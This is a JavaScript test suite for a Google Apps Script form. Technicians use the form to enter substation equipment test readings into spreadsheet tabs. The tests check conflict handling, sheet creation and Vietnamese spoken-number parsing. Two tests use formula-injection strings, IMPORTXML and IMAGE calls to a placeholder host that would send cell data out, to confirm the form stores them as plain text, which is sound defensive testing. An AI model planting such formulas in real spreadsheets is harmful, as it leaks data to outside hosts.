// Form nhập phiếu hiện trường trên điện thoại (tools/gsheet/apps-script/NhapLieu.gs): mô hình form đọc từ tab phiếu,
// ghi theo khóa ô, chặn ghi đè khi ô đã bị người khác sửa, chuẩn hóa số thập phân. Tên trạm / thiết bị giả.
'use strict';
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const h = require('./harness.js');

const DIR = path.join(h.ROOT, 'tools', 'gsheet', 'apps-script');
const read = f => fs.readFileSync(path.join(DIR, f), 'utf8').replace(/if \(typeof module[\s\S]*$/, '');
function loadGs(globals = {}) {
  const ctx = Object.assign({ console, Date }, globals);
  vm.createContext(ctx);
  vm.runInContext(read('Spec.gs') + '\n' + read('Code.gs') + '\n' + read('NhapLieu.gs'), ctx);
  return ctx;
}
// Bảng giá trị A..J của một phiếu mới tạo từ mẫu (mục đều đang tích "Thực hiện")
const valuesOf = (g, t) => g.layoutRows(t).map(r => (r.check ? r.v.map((x, i) => (i === g.C0 - 1 ? true : x)) : r.v.slice()).slice(0, g.C0 - 1 + g.NV));
const J = x => JSON.parse(JSON.stringify(x));

test('mô hình form: đủ ô nhập như tiến độ phiếu, kiểu ô theo biểu mẫu app, lựa chọn, nhãn cột', () => {
  const g = loadGs();
  g.SPEC.templates.forEach(t => {
    const vals = valuesOf(g, t);
    const m = g.formModel(t, vals);
    assert.strictEqual(m.cells.length, g.progressOf(vals).n, `${t.id}: số ô form = số ô tính tiến độ`);
    assert.strictEqual(new Set(m.cells.map(c => c.id)).size, m.cells.length, `${t.id}: mã ô không trùng`);
    m.cells.forEach(c => assert.ok(c.sec >= 0 && m.sections[c.sec].cells.includes(m.cells.indexOf(c))));
  });
  const csv = g.templateById('CSV_ZNO');
  const m = J(g.formModel(csv, valuesOf(g, csv)));
  const cell = k => m.cells.find(c => c.k === k);
  assert.strictEqual(cell('csv.ir.e1.A').kind, 'num');
  assert.strictEqual(cell('csv.ir.e1.A').col, 'Pha A');
  assert.strictEqual(cell('csv.ir.e1.A').row, 'Tầng dưới (phần tử 1)');
  assert.strictEqual(cell('visual.eval').kind, 'opt');
  assert.ok(cell('visual.eval').opts.includes('Đạt'));
  assert.strictEqual(cell('meta.remark').kind, 'long');
  assert.strictEqual(cell('ir.t').kind, 'num');
  assert.strictEqual(cell('meta.manuf').kind, 'text');
  // hàng chữ trong bảng (kiểu loại sứ của kháng dầu) → bàn phím chữ
  const kh = g.templateById('KH_3P');
  const mk = J(g.formModel(kh, valuesOf(g, kh)));
  const sType = mk.cells.find(c => /^kh\.b\.type\./.test(c.k));
  assert.ok(sType && sType.kind === 'text', 'kiểu loại sứ là ô chữ');
  assert.strictEqual(mk.cells.find(c => /^kh\.b\.tgd1\./.test(c.k)).kind, 'num');
});

test('ghi theo khóa ô: chuẩn hóa dấu thập phân, chặn ghi đè ô người khác đã sửa, chặn ô không nhập được', () => {
  const g = loadGs();
  const t = g.templateById('CSV_ZNO');
  const vals = valuesOf(g, t);
  const m = g.formModel(t, vals);
  const c = m.cells.find(x => x.k === 'csv.ir.e1.A');
  const r = J(g.formApply(vals, [{ key: c.key, i: c.i, old: '', val: ' 25000.5 ', kind: 'num' }]));
  assert.strictEqual(r.writes.length, 1);
  assert.strictEqual(r.writes[0].val, '25000,5');
  const row = vals.findIndex(v => v[0] === c.key);
  assert.strictEqual(r.writes[0].row, row + 1);
  assert.strictEqual(r.writes[0].col, g.C0 + c.i);
  assert.strictEqual(vals[row][g.C0 - 1 + c.i], '25000,5');
  // người khác đã ghi 25000,5; máy này vẫn thấy ô trống → không ghi đè, báo xung đột
  const r2 = J(g.formApply(vals, [{ key: c.key, i: c.i, old: '', val: '26000', kind: 'num' }]));
  assert.deepStrictEqual([r2.writes.length, r2.conflicts.length, r2.conflicts[0].cur], [0, 1, '25000,5']);
  // chọn "Ghi số của tôi" (force) → ghi
  assert.strictEqual(g.formApply(vals, [{ key: c.key, i: c.i, old: '', val: '26000', force: true }]).writes.length, 1);
  // không đổi → không ghi
  assert.strictEqual(g.formApply(vals, [{ key: c.key, i: c.i, old: '26000', val: '26000' }]).writes.length, 0);
  // ô không áp dụng / thông tin phiếu / khóa lạ → lỗi, không ghi
  const bad = J(g.formApply(vals, [
    { key: '#I|tram', i: 0, old: '', val: 'Trạm khác' },
    { key: '#I|trangthai', i: 0, old: 'Đang nhập', val: 'Gì đó' },
    { key: c.key, i: 7, old: '', val: '1' },
    { key: '#R|khong|co|1', i: 0, old: '', val: '1' },
    { key: '#S|head', i: 0, old: true, val: false },
  ]));
  assert.deepStrictEqual([bad.writes.length, bad.errors.length], [0, 5]);
  // trạng thái hợp lệ
  const st = J(g.formApply(vals, [{ key: '#I|trangthai', i: 0, old: 'Đang nhập', val: 'Xong hiện trường' }]));
  assert.strictEqual(st.writes.length, 1);
  // bỏ tích một mục → ghi ô tích + ẩn mục
  const sec = J(g.formApply(vals, [{ key: '#S|leak', i: 0, old: true, val: false }]));
  assert.deepStrictEqual([sec.writes.length, sec.toggles.length, sec.toggles[0].on], [1, 1, false]);
  assert.strictEqual(g.progressOf(vals).n < m.cells.length, true, 'mục bỏ tích không tính vào tiến độ');
});

test('apiOpen / apiSave trên bảng tính giả: ghi đúng tab phiếu, tiến độ, đánh giá nhanh; không nhầm phiếu cùng mẫu', () => {
  const chain = o => new Proxy(o, { get: (x, k) => (k in x ? x[k] : () => chain(x)) });
  const sheets = [];
  function makeSheet(name, values) {
    const cells = values.map(r => r.slice());
    const sh = chain({
      getName: () => name, getType: () => 'GRID', getMaxColumns: () => 26, getLastRow: () => cells.length, getParent: () => ss,
      getRange: (r, c, nr = 1, nc = 1) => { const rg = chain({
        getValues: () => Array.from({ length: nr }, (_, i) => Array.from({ length: nc }, (_, j) => ((cells[r - 1 + i] || [])[c - 1 + j] ?? ''))),
        getValue: () => ((cells[r - 1] || [])[c - 1] ?? ''),
        setValue: v => { (cells[r - 1] = cells[r - 1] || [])[c - 1] = v; },
        setValues: v => { v.forEach((row, i) => row.forEach((x, j) => { (cells[r - 1 + i] = cells[r - 1 + i] || [])[c - 1 + j] = x; })); return rg; },
      }); return rg; },
      _cells: cells,
    });
    sheets.push(sh);
    return sh;
  }
  const ss = chain({ getSheetByName: n => sheets.find(s => s.getName() === n) || null, getSheets: () => sheets.slice(), getName: () => 'Phiếu giả' });
  const g = loadGs({
    SpreadsheetApp: { getActive: () => ss, flush: () => {}, SheetType: { GRID: 'GRID', OBJECT: 'OBJECT' } },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
  });
  const t = g.templateById('DCL');
  const info = (vals, k, x) => { vals.find(v => v[0] === '#I|' + k)[g.C0 - 1] = x; return vals; };
  const v1 = info(info(info(valuesOf(g, t), 'tram', 'TBA Giả'), 'thietbi', 'DCL 171-1'), 'trangthai', 'Đang nhập');
  const v2 = info(info(valuesOf(g, t), 'tram', 'TBA Giả'), 'thietbi', 'DCL 172-1');
  const s1 = makeSheet('TBA Giả_DCL 171-1_2026-12-21', v1);
  const s2 = makeSheet('TBA Giả_DCL 172-1_2026-12-21', v2);
  makeSheet('MAU_DCL', valuesOf(g, t));
  // Trang tính biểu đồ: getRange báo lỗi như Apps Script
  sheets.push(chain({ getName: () => 'Biểu đồ', getType: () => 'OBJECT', getLastRow: () => 40,
    getRange: () => { throw new Error('Hành động này không được hỗ trợ cho trang tính OBJECT.'); } }));

  const list = J(g.apiList()).list;
  assert.deepStrictEqual(list.map(x => x.thietbi), ['DCL 171-1', 'DCL 172-1'], 'không liệt kê tab mẫu');
  const m = J(g.apiOpen(s1.getName()));
  assert.strictEqual(m.info.thietbi, 'DCL 171-1');
  const c = m.cells.find(x => /^dcl\.ir\.main\.A$/.test(x.k)) || m.cells.find(x => x.kind === 'num');
  const r = J(g.apiSave(s1.getName(), [{ key: c.key, i: c.i, old: '', val: '5000', kind: 'num' }]));
  assert.deepStrictEqual([r.saved, r.conflicts.length, r.errors.length], [1, 0, 0]);
  const row = s1._cells.findIndex(v => v[0] === c.key);
  assert.strictEqual(s1._cells[row][g.C0 - 1 + c.i], '5000');
  assert.strictEqual(s2._cells[row][g.C0 - 1 + c.i], '', 'phiếu cùng mẫu của thiết bị khác không bị ghi');
  assert.match(r.progress, /^1\//);
  assert.throws(() => g.apiOpen('MAU_DCL'), /Không thấy phiếu/);
  assert.throws(() => g.apiOpen('Biểu đồ'), /Không thấy phiếu/);
  assert.throws(() => g.apiSave('Không có', []), /Không thấy phiếu/);
});

test('tạo phiếu ở hiện trường: danh mục trạm → thiết bị, phiếu trùng, ngày', () => {
  const g = loadGs();
  const rows = [
    ['TBA Giả 1', 'DCL 171-1', 'Dao cách ly — 1 bộ truyền động', '', '', 'SCT-GIA-1', '', '', 'eq-gia-1', ' 171 '],
    ['TBA Giả 1', 'DCL 171-1', '', '', '', '', '', '', ''],
    ['TBA Giả 1', 'MC 171', 'Mẫu không có', '', '', '', '', '', ''],
    ['TBA Giả 2', 'CSV 172', '', '', '', '', '', '', ''],
    ['', 'Thiếu trạm', '', '', '', '', '', '', ''],
  ];
  const tpl = g.SPEC.templates.find(t => /^Dao cách ly/.test(t.label)) || g.SPEC.templates[0];
  rows[0][2] = tpl.label;
  const c = J(g.formCatalog(rows, g.SPEC.templates, g.SPEC.cycles));
  assert.deepStrictEqual(c.trams.map(t => [t.tram, t.devices.map(d => d.tb)]), [['TBA Giả 1', ['DCL 171-1', 'MC 171']], ['TBA Giả 2', ['CSV 172']]]);
  assert.deepStrictEqual(c.trams[0].devices[0], { tb: 'DCL 171-1', mau: tpl.label, serial: 'SCT-GIA-1', eqid: 'eq-gia-1', bay: '171' });
  assert.strictEqual(c.trams[0].devices[1].bay, '', 'danh mục cũ chưa có cột Ngăn → ngăn trống');
  assert.strictEqual(c.trams[0].devices[1].mau, '', 'mẫu lạ trong danh mục không được chọn sẵn');
  assert.strictEqual(c.cycles.length, g.SPEC.cycles.length);

  const list = [
    { name: 'a', tram: 'TBA Giả 1', thietbi: 'DCL 171-1', trangthai: 'Đang nhập' },
    { name: 'b', tram: 'TBA Giả 1', thietbi: 'DCL 171-1', trangthai: 'Đã lấy vào app' },
    { name: 'c', tram: 'TBA Giả 1', thietbi: 'MC 171', trangthai: 'Xong hiện trường' },
  ];
  assert.deepStrictEqual(g.formDupes(list, ' tba giả 1', 'DCL 171-1 ').map(x => x.name), ['a']);
  assert.deepStrictEqual(g.formDupes(list, 'TBA Giả 2', 'DCL 171-1'), []);

  const d = g.formDate('2026-12-21');
  assert.deepStrictEqual([d.getFullYear(), d.getMonth(), d.getDate()], [2026, 11, 21]);
  assert.strictEqual(g.formDate('2026-02-30'), null);
  assert.strictEqual(g.formDate('21/12/2026'), null);
});

test('apiCreate trên bảng tính giả: tạo tab từ mẫu, điền thông tin; hỏi khi thiết bị đã có phiếu đang mở', () => {
  const chain = o => new Proxy(o, { get: (x, k) => (k in x ? x[k] : () => chain(x)) });
  const sheets = [];
  function makeSheet(name, values) {
    const cells = values.map(r => r.slice());
    const sh = chain({
      getName: () => name, setName: n => { name = n; return sh; }, getType: () => 'GRID', getMaxColumns: () => 26, getLastRow: () => cells.length, getSheetId: () => 1,
      copyTo: () => makeSheet(name + ' (bản sao)', cells),
      getRange: (r, c, nr = 1, nc = 1) => { const get = () => Array.from({ length: nr }, (_, i) => Array.from({ length: nc }, (_, j) => ((cells[r - 1 + i] || [])[c - 1 + j] ?? '')));
        const rg = chain({
          getValues: get, getDisplayValues: get, getValue: () => ((cells[r - 1] || [])[c - 1] ?? ''),
          setValue: v => { (cells[r - 1] = cells[r - 1] || [])[c - 1] = v; return rg; },
          setValues: v => { v.forEach((row, i) => row.forEach((x, j) => { (cells[r - 1 + i] = cells[r - 1 + i] || [])[c - 1 + j] = x; })); return rg; },
        }); return rg; },
      _cells: cells,
    });
    sheets.push(sh);
    return sh;
  }
  const ss = chain({ getSheetByName: n => sheets.find(s => s.getName() === n) || null, getSheets: () => sheets.slice(), getName: () => 'Phiếu giả',
    getSpreadsheetTimeZone: () => 'Asia/Ho_Chi_Minh' });
  const pad = n => String(n).padStart(2, '0');
  const g = loadGs({
    SpreadsheetApp: { getActive: () => ss, flush: () => {}, SheetType: { GRID: 'GRID' }, newRichTextValue: () => chain({}) },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    Utilities: { formatDate: (d, tz, f) => f.replace('yyyy', d.getFullYear()).replace('MM', pad(d.getMonth() + 1)).replace('dd', pad(d.getDate())) },
  });
  const t = g.templateById('DCL');
  makeSheet('HOME', Array.from({ length: 12 }, () => ['']));
  makeSheet('DM_THIETBI', [g.DM_COLS || ['Trạm'], ['TBA Giả', 'DCL 171-1', t.label, 'Hãng giả', '', 'SCT-GIA-1', '', '', 'eq-gia-1']]);
  makeSheet('MAU_DCL', valuesOf(g, t));

  const info = J(g.apiNewInfo());
  assert.deepStrictEqual(info.trams.map(x => x.tram), ['TBA Giả']);
  assert.match(info.today, /^\d{4}-\d{2}-\d{2}$/);
  assert.throws(() => g.apiCreate({ tram: 'TBA Giả', thietbi: 'DCL 171-1', mau: t.label, chuky: g.SPEC.cycles[0][1], ngay: '2026-13-01' }), /Ngày/);
  assert.throws(() => g.apiCreate({ tram: 'TBA Giả', thietbi: '', mau: t.label, chuky: g.SPEC.cycles[0][1], ngay: '2026-12-21' }), /Thiếu: Thiết bị/);

  const o = { tram: 'TBA Giả', thietbi: 'DCL 171-1', mau: t.label, chuky: g.SPEC.cycles[0][1], ngay: '2026-12-21', nguoi: 'Người Giả' };
  const r = J(g.apiCreate(o));
  assert.strictEqual(r.name, 'TBA Giả_DCL 171-1_2026-12-21');
  const m = J(g.apiOpen(r.name));
  assert.deepStrictEqual([m.info.tram, m.info.thietbi, m.info.ngay, m.info.nguoi], ['TBA Giả', 'DCL 171-1', '21/12/2026', 'Người Giả']);
  assert.strictEqual(m.cells.find(c => c.k === 'meta.serial').val, 'SCT-GIA-1', 'số chế tạo lấy từ danh mục');
  const sh = sheets.find(s => s.getName() === r.name);
  assert.strictEqual(sh._cells.find(v => v[0] === '#I|eqid')[g.C0 - 1], 'eq-gia-1', 'phiếu mang mã thiết bị để app khớp');
  assert.strictEqual(sheets.find(s => s.getName() === 'MAU_DCL')._cells.find(v => v[0] === '#I|tram')[g.C0 - 1], '', 'tab mẫu không bị ghi');

  // HOME: trạm, thiết bị, người thí nghiệm gõ từ form không được thành công thức
  const home = sheets.find(s => s.getName() === 'HOME'), row = () => home._cells[home._cells.length - 1].slice(1, 7);
  assert.deepStrictEqual(J(row()).filter((x, i) => i !== 2 && i !== 3), ['TBA Giả', 'DCL 171-1', '21/12/2026', 'Người Giả']);

  const dup = J(g.apiCreate(o));
  assert.deepStrictEqual(dup.dupes.map(x => x.name), [r.name], 'đã có phiếu đang mở → hỏi, không tạo');
  const r2 = J(g.apiCreate(Object.assign({ force: true }, o)));
  assert.strictEqual(r2.name, r.name + '-2');

  // xóa mềm: tab đổi tên XOA_…, không còn trong danh sách nhập / kiểm tra trùng, khôi phục được
  const d = J(g.apiDelete(r2.name));
  assert.strictEqual(d.name, 'XOA_' + r2.name);
  assert.ok(sheets.some(s => s.getName() === d.name), 'tab vẫn còn (chỉ đổi tên, ẩn)');
  const L = J(g.apiList()).list;
  assert.deepStrictEqual(L.filter(x => !x.deleted).map(x => x.name), [r.name]);
  assert.deepStrictEqual(L.filter(x => x.deleted).map(x => x.name), [d.name]);
  assert.throws(() => g.apiOpen(d.name), /Không thấy phiếu/, 'phiếu đã xóa không mở để nhập');
  assert.throws(() => g.apiSave(d.name, []), /Không thấy phiếu/);
  assert.throws(() => g.apiDelete(d.name), /Không thấy phiếu/);
  assert.throws(() => g.apiRestore(r.name), /Không thấy phiếu đã xóa/, 'chỉ khôi phục tab XOA_');
  const back = J(g.apiRestore(d.name));
  assert.strictEqual(back.name, r2.name, 'khôi phục về đúng tên (mã phiếu)');
  assert.strictEqual(J(g.apiList()).list.filter(x => x.deleted).length, 0);
  const evil = '=IMPORTXML("https://x.test/?"&A1,"//a")';
  g.apiCreate(Object.assign({}, o, { tram: evil, thietbi: '+1+A1', nguoi: '@A1' }));
  assert.deepStrictEqual([row()[0], row()[1], row()[5]], ["'" + evil, "'+1+A1", "'@A1"]);
});

test('Apps Script: tệp HTML của form có thật và không trùng tên tệp .gs (Apps Script báo trùng tên)', () => {
  const src = fs.readFileSync(path.join(DIR, 'NhapLieu.gs'), 'utf8');
  const name = (/createHtmlOutputFromFile\('([^']+)'\)/.exec(src) || [])[1];
  assert.ok(name && fs.existsSync(path.join(DIR, name + '.html')), 'doGet trỏ tới ' + name + '.html');
  const gs = fs.readdirSync(DIR).filter(f => f.endsWith('.gs')).map(f => f.slice(0, -3));
  const html = fs.readdirSync(DIR).filter(f => f.endsWith('.html')).map(f => f.slice(0, -5));
  html.forEach(h => assert.ok(!gs.includes(h), h + '.html trùng tên ' + h + '.gs'));
});

test('DM_THIETBI trên Google Sheet cùng cột với danh mục app chép sang (Ngăn ở cột cuối)', () => {
  const g = loadGs();
  const src = fs.readFileSync(path.join(h.ROOT, 'js', 'domain', 'field-sheet.js'), 'utf8');
  const head = JSON.parse((/const CATALOG_HEAD = (\[[^\]]*\])/.exec(src) || [])[1].replace(/'/g, '"'));
  assert.deepStrictEqual(J(g.DM_COLS), head);
  assert.strictEqual(head[g.DM_BAY], 'Ngăn');
  assert.strictEqual(head[g.DM_EQID], 'Mã thiết bị (CSDL)');
});

test('form: ô của cùng một bảng mang chung mã bảng (gid) để hiện cả bảng, các pha cùng lúc', () => {
  const g = loadGs();
  g.SPEC.templates.forEach(t => {
    const m = J(g.formModel(t, valuesOf(g, t)));
    const grids = {};
    m.cells.forEach(c => {
      if ('col' in c) { assert.ok(Number.isInteger(c.gid), `${t.id} ${c.k} thiếu gid`); (grids[c.gid] = grids[c.gid] || new Set()).add(c.grid + '|' + c.sec); }
      else assert.strictEqual(c.gid, undefined);
    });
    Object.values(grids).forEach(s => assert.strictEqual(s.size, 1, `${t.id}: một gid chỉ thuộc một bảng`));
  });
});

test('form: chọn nhanh điện áp đo cách điện — cao thế 2500/5000 V, cuộn thứ cấp TU/TI 500/1000 V', () => {
  const g = loadGs();
  const quick = id => J(g.formModel(g.templateById(id), valuesOf(g, g.templateById(id)))).cells.filter(c => c.quick);
  ['CSV_ZNO', 'DCL', 'MC_SF6_2', 'KH_3P', 'KK_KI', 'MBA_110'].forEach(id => {
    const q = quick(id);
    assert.ok(q.length, id + ' có ô chọn nhanh');
    q.forEach(c => { assert.deepStrictEqual(c.quick.vals, ['2500', '5000'], id + ' ' + c.k); assert.strictEqual(c.colKey, 'u'); });
  });
  const mba = J(g.formModel(g.templateById('MBA_110'), valuesOf(g, g.templateById('MBA_110')))).cells;
  assert.ok(mba.filter(c => /^ir\.meas\./.test(c.k) && c.colKey === 'u' && /Lõi từ|Gông từ/.test(c.row)).every(c => !c.quick), 'hàng lõi từ / gông từ không gợi ý cao thế');
  ['TU_CVT', 'TU_IND', 'TI_OIL'].forEach(id => assert.deepStrictEqual(quick(id).map(c => [c.k, c.quick.vals]), [['ir.u', ['500', '1000']]], id));
  // các ô kV (tgδ, thử AC) không có gợi ý V
  assert.ok(quick('MBA_110').every(c => /^ir\./.test(c.k)));
});

// Nhập bằng giọng nói: hàm speechNum trong <script id="speech"> của FormNhapLieu.html
function loadSpeech() {
  const html = fs.readFileSync(path.join(DIR, 'FormNhapLieu.html'), 'utf8');
  const m = /<script id="speech">([\s\S]*?)<\/script>/.exec(html);
  assert.ok(m, 'có khối <script id="speech">');
  const ctx = {}; vm.createContext(ctx); vm.runInContext(m[1].replace(/if \(typeof module[\s\S]*$/, ''), ctx);
  return ctx.speechNum;
}

test('giọng nói: số đọc tiếng Việt → chữ ghi vào ô (dấu phẩy thập phân, không dấu chấm nghìn)', () => {
  const sn = loadSpeech();
  const cases = [
    ['sáu mươi nghìn', '60000'], ['một trăm nghìn', '100000'], ['một nghìn hai trăm', '1200'], ['một nghìn không trăm linh năm', '1005'],
    ['hai mươi lăm', '25'], ['hai mươi mốt', '21'], ['ba mươi tư', '34'], ['mười lăm', '15'], ['hai lăm', '25'], ['một trăm linh năm', '105'],
    ['ba trăm năm mươi', '350'], ['bốn nghìn năm trăm', '4500'], ['một triệu hai trăm nghìn', '1200000'], ['năm', '5'],
    ['một phẩy năm', '1,5'], ['không phẩy không năm', '0,05'], ['một phẩy hai mươi lăm', '1,25'], ['mười hai phẩy năm', '12,5'], ['không chấm tám', '0,8'],
    ['60.000', '60000'], ['1,5', '1,5'], ['0.62', '0,62'], ['60000', '60000'], ['60 nghìn', '60000'], ['5 phẩy 2', '5,2'],
    ['lớn hơn mười nghìn', '> 10000'], ['âm năm', '-5'], ['năm trăm vôn', '500'], ['hai nghìn mê ga ôm', '2000'], ['Sáu Mươi Nghìn', '60000'],
    ['sáu mươi nghìn.', '60000'], ['xin chào', ''], ['không đo', ''], ['Đạt', ''], ['không có', ''], ['', ''], [null, ''],
  ];
  cases.forEach(([say, want]) => assert.strictEqual(sn(say), want, JSON.stringify(say)));
});

test('giọng nói: không dùng micro của trang (khung Apps Script chặn); chữ do micro bàn phím ghi vào ô số được đổi thành số khi lưu', () => {
  const html = fs.readFileSync(path.join(DIR, 'FormNhapLieu.html'), 'utf8');
  assert.doesNotMatch(html, /SpeechRecognition|data-act="mic"/, 'không còn nút 🎤 của trang (treo trên điện thoại, bị chặn trên máy tính)');
  assert.match(html, /function spoken\(raw, kind\) \{/);
  assert.match(html, /var val = normVal\(spoken\(v\.value, c\.kind\), c\.kind\);/, 'trang một ô');
  assert.match(html, /var val = normVal\(spoken\(el\.value, c\.kind\), c\.kind\);/, 'trang bảng');
  assert.strictEqual((html.match(/'Gõ chữ \/ đọc số \(🎤 bàn phím\)'/g) || []).length, 3);
});

test('apiSave: chữ có dạng công thức được ghi là chữ (thêm \'), số âm/dương và chữ thường giữ nguyên', () => {
  const g = loadGs();
  for (const v of ['=IMPORTXML("https://x.test/?"&A1,"//a")', '@A1', '+A1', '-A1+1', '=1+1', '+1+IMAGE("https://x.test/")', '-1+A1', '+(A1)']) assert.strictEqual(g.cellSafe(v), "'" + v, v);
  for (const v of ['-5', '+1,25', '-0,3', '-1.5E-3', '-5 %', '5000', 'Đạt', 'không đo', '', true, false]) assert.strictEqual(g.cellSafe(v), v, String(v));
  const src = fs.readFileSync(path.join(DIR, 'NhapLieu.gs'), 'utf8');
  assert.ok(/setValue\(cellSafe\(w\.val\)\)/.test(src), 'apiSave ghi qua cellSafe');
});
